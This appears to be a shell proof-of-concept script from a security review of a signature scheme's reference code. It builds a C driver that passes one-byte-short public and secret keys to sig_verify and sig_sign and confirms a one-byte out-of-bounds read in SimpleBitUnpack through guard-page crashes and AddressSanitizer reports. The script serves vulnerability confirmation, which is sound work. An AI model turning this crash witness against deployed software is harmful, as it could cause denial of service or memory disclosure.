#!/bin/sh
# sign-07-9 extension (GH #423): reference SIG_AlgorithmInstance.c ignores
# pk_len_bytes in sig_verify (:55-61) and sk_len_bytes in sig_sign (:46-53)
# across CS-128, CS-256, and CS-512 (the optimized trees do not ship
# SIG_AlgorithmInstance.c). Passing a 1-byte-short key buffer (PUBLICKEYBYTES-1
# or SECRETKEYBYTES-1) causes SimpleBitUnpack (conversion.c:130/120/145) to
# read 1 byte past the buffer.
# Verifies across all 3 reference trees:
#   - GCC -O2 PROT_NONE guard page: 3/3 full-length controls pass; 6/6 short
#     keys (pk-1, sk-1) crash with SIGSEGV (139).
#   - GCC ASan (-O1 -g -fsanitize=address): 3/3 full-length controls clean;
#     6/6 short keys report heap-buffer-overflow READ of size 1 in
#     SimpleBitUnpack at conversion.c:130 (CS-128), :120 (CS-256), :145 (CS-512).
set -u

ROOT="$(cd "$(dirname "$0")/.." && pwd)" || exit 2
TMPDIR="${TMPDIR:-/tmp}"
WORK=$(mktemp -d "${TMPDIR%/}/sign07_9_keys.XXXXXX") || exit 2
trap 'rm -rf "$WORK"' EXIT HUP INT TERM
ulimit -c 0 2>/dev/null

command -v gcc >/dev/null 2>&1 || { echo 'SKIP sign-07-9: gcc unavailable'; exit 77; }
bad() { echo "NOT CONFIRMED sign-07-9: $1"; exit 1; }

IMPL="$ROOT/sign-07/Implementations"
for L in 128 256 512; do
    d="$IMPL/Reference_Implementation/CS-$L"
    [ -f "$d/SIG_AlgorithmInstance.c" ] || bad "missing $d/SIG_AlgorithmInstance.c"
    tr -d '\r' < "$d/SIG_AlgorithmInstance.c" | grep -Fq 'return CS_Sign(sn, sk, m, m_len_bytes);' &&
        tr -d '\r' < "$d/SIG_AlgorithmInstance.c" | grep -Fq 'return CS_Verify(pk, m, m_len_bytes, sn) != true;' ||
        bad "$d/SIG_AlgorithmInstance.c differs from shipped source"
    [ ! -e "$IMPL/Optimized_Implementation/CS-$L/SIG_AlgorithmInstance.c" ] ||
        bad "unexpected Optimized SIG_AlgorithmInstance.c in CS-$L"
done
echo 'source: reference sig_sign and sig_verify ignore sk_len_bytes and pk_len_bytes across CS-128/256/512 (absent in Optimized)'

mkdir -p "$WORK/inc"
cat <<'EOF' > "$WORK/inc/NTT.h"
#ifndef NGCC_NTT_FORWARD_H
#define NGCC_NTT_FORWARD_H
#define MultiplyNTT MultiplyNTT_unused_decl
#include "ntt.h"
#undef MultiplyNTT
#endif
EOF

cat <<'EOF' > "$WORK/driver.c"
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/wait.h>
#include <unistd.h>
#include "params.h"
#include "SIG_AlgorithmInstance.h"
#include "drng.h"

DRNG_ctx drng_algorithm;

static int run_guarded_verify(const unsigned char *pk, unsigned long long pklen,
                              unsigned char *sig, unsigned long long siglen,
                              unsigned char *m, unsigned long long mlen)
{
    size_t pg = (size_t)sysconf(_SC_PAGESIZE);
    size_t np = ((size_t)pklen + pg - 1) / pg;
    unsigned char *buf = mmap(NULL, (np + 1) * pg, PROT_READ | PROT_WRITE,
                              MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (buf == MAP_FAILED || mprotect(buf + np * pg, pg, PROT_NONE) != 0)
        return -1;
    unsigned char *p = buf + np * pg - pklen;
    memcpy(p, pk, (size_t)pklen);
    fflush(stdout);
    pid_t pid = fork();
    if (pid == 0)
        _exit(sig_verify(p, pklen, sig, siglen, m, mlen) == 0 ? 0 : 1);
    int st = 0;
    waitpid(pid, &st, 0);
    munmap(buf, (np + 1) * pg);
    return WIFSIGNALED(st) ? 128 + WTERMSIG(st) : WEXITSTATUS(st);
}

static int run_guarded_sign(const unsigned char *sk, unsigned long long sklen,
                            unsigned char *m, unsigned long long mlen)
{
    size_t pg = (size_t)sysconf(_SC_PAGESIZE);
    size_t np = ((size_t)sklen + pg - 1) / pg;
    unsigned char *buf = mmap(NULL, (np + 1) * pg, PROT_READ | PROT_WRITE,
                              MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (buf == MAP_FAILED || mprotect(buf + np * pg, pg, PROT_NONE) != 0)
        return -1;
    unsigned char *p = buf + np * pg - sklen;
    memcpy(p, sk, (size_t)sklen);
    fflush(stdout);
    pid_t pid = fork();
    if (pid == 0) {
        unsigned char out[SIGNATUREBYTES];
        unsigned long long outlen = 0;
        _exit(sig_sign(p, sklen, m, mlen, out, &outlen) == 0 ? 0 : 1);
    }
    int st = 0;
    waitpid(pid, &st, 0);
    munmap(buf, (np + 1) * pg);
    return WIFSIGNALED(st) ? 128 + WTERMSIG(st) : WEXITSTATUS(st);
}

int main(int argc, char **argv)
{
    uint8_t seed[48];
    memset(seed, 0x24, sizeof seed);
    init_random_number(&drng_algorithm, seed, sizeof seed);

    unsigned long long PL = sig_get_pk_len_bytes();
    unsigned long long SL = sig_get_sk_len_bytes();
    unsigned long long NL = sig_get_sn_len_bytes();
    unsigned long long a = 0, b = 0, siglen = 0;
    unsigned char *pk = malloc((size_t)PL);
    unsigned char *sk = malloc((size_t)SL);
    unsigned char *sig = malloc((size_t)NL);
    unsigned char msg[28] = "sign-07-9 short key witness";

    if (!pk || !sk || !sig)
        return 2;
    if (sig_keygen(pk, &a, sk, &b) != 0 || sig_sign(sk, SL, msg, sizeof msg, sig, &siglen) != 0) {
        puts("keygen/sign failed");
        return 2;
    }

    const char *mode = argc > 1 ? argv[1] : "guard";
    if (strcmp(mode, "guard") == 0) {
        int vp_full = run_guarded_verify(pk, PL, sig, siglen, msg, sizeof msg);
        int sp_full = run_guarded_sign(sk, SL, msg, sizeof msg);
        int vp_short = run_guarded_verify(pk, PL - 1, sig, siglen, msg, sizeof msg);
        int sp_short = run_guarded_sign(sk, SL - 1, msg, sizeof msg);
        printf("pk=%llu sk=%llu guard_full(pk=%d,sk=%d) guard_short(pk-1=%d,sk-1=%d)\n",
               PL, SL, vp_full, sp_full, vp_short, sp_short);
        free(pk); free(sk); free(sig);
        return (vp_full == 0 && sp_full == 0 && vp_short == 139 && sp_short == 139) ? 0 : 1;
    }

    if (strcmp(mode, "asan-full") == 0) {
        unsigned char *out = malloc((size_t)NL);
        unsigned long long outlen = 0;
        int vrc = sig_verify(pk, PL, sig, siglen, msg, sizeof msg);
        int src = sig_sign(sk, SL, msg, sizeof msg, out, &outlen);
        printf("asan-full verify=%d sign=%d\n", vrc, src);
        free(out); free(pk); free(sk); free(sig);
        return (vrc == 0 && src == 0) ? 0 : 1;
    }

    if (strcmp(mode, "asan-pk") == 0) {
        unsigned char *short_pk = malloc((size_t)(PL - 1));
        memcpy(short_pk, pk, (size_t)(PL - 1));
        int vrc = sig_verify(short_pk, PL - 1, sig, siglen, msg, sizeof msg);
        printf("asan-pk verify=%d\n", vrc);
        free(short_pk); free(pk); free(sk); free(sig);
        return 0;
    }

    if (strcmp(mode, "asan-sk") == 0) {
        unsigned char *short_sk = malloc((size_t)(SL - 1));
        unsigned char *out = malloc((size_t)NL);
        unsigned long long outlen = 0;
        memcpy(short_sk, sk, (size_t)(SL - 1));
        int src = sig_sign(short_sk, SL - 1, msg, sizeof msg, out, &outlen);
        printf("asan-sk sign=%d\n", src);
        free(out); free(short_sk); free(pk); free(sk); free(sig);
        return 0;
    }

    return 2;
}
EOF

asan=yes
echo 'int main(void){return 0;}' > "$WORK/probe.c"
gcc -fsanitize=address -o "$WORK/probe" "$WORK/probe.c" 2>/dev/null && "$WORK/probe" || asan=

SRC='SIG_AlgorithmInstance.c auxfunc.c bits-hints.c conversion.c cs.c drng.c encodings.c ntt.c sampling.c'
FL="-std=gnu11 -Wno-error=implicit-int -fcommon -w -I. -I$WORK/inc"

for L in 128 256 512; do
    d="$IMPL/Reference_Implementation/CS-$L"
    (cd "$d" && gcc -O2 $FL -o "$WORK/guard_$L" "$WORK/driver.c" $SRC -lm) >"$WORK/log_g_$L" 2>&1 &
    if [ -n "$asan" ]; then
        (cd "$d" && gcc -O1 -g -fsanitize=address -fno-omit-frame-pointer $FL \
            -o "$WORK/asan_$L" "$WORK/driver.c" $SRC -lm) >"$WORK/log_a_$L" 2>&1 &
    fi
done
wait

for spec in 128:130 256:120 512:145; do
    L=${spec%%:*}
    line=${spec#*:}
    [ -x "$WORK/guard_$L" ] || { cat "$WORK/log_g_$L"; bad "CS-$L guard build failed"; }
    out_g=$("$WORK/guard_$L" guard) || { echo "$out_g"; bad "CS-$L guard-page test failed"; }

    asan_note="asan=skipped"
    if [ -n "$asan" ]; then
        [ -x "$WORK/asan_$L" ] || { cat "$WORK/log_a_$L"; bad "CS-$L ASan build failed"; }
        ASAN_OPTIONS=detect_leaks=0 "$WORK/asan_$L" asan-full >"$WORK/af_$L" 2>&1 ||
            { cat "$WORK/af_$L"; bad "CS-$L ASan full-length control failed"; }
        grep -q 'AddressSanitizer' "$WORK/af_$L" && bad "CS-$L ASan full-length control reported error"

        for kind in pk sk; do
            ASAN_OPTIONS=detect_leaks=0 "$WORK/asan_$L" "asan-$kind" >"$WORK/a_${kind}_$L" 2>&1
            grep -q 'AddressSanitizer: heap-buffer-overflow' "$WORK/a_${kind}_$L" &&
                grep -q 'READ of size 1' "$WORK/a_${kind}_$L" &&
                grep -q 'in SimpleBitUnpack' "$WORK/a_${kind}_$L" &&
                grep -q "conversion.c:$line" "$WORK/a_${kind}_$L" &&
                grep -q 'located 0 bytes after' "$WORK/a_${kind}_$L" ||
                { tail -25 "$WORK/a_${kind}_$L"; bad "CS-$L ASan $kind-1 did not hit conversion.c:$line"; }
        done
        asan_note="asan=full_clean,pk-1/sk-1:READ1@SimpleBitUnpack(conversion.c:$line)"
    fi

    echo "Reference CS-$L: $out_g | $asan_note"
done

echo 'ATTACK sign-07-9 short-key extension CS-128/256/512 reference CONFIRMED: 6/6 short keys (pk-1, sk-1) fault with SIGSEGV at guard page and hit ASan READ of size 1 in SimpleBitUnpack (conversion.c:130/120/145); 3/3 full-length controls pass'
exit 0
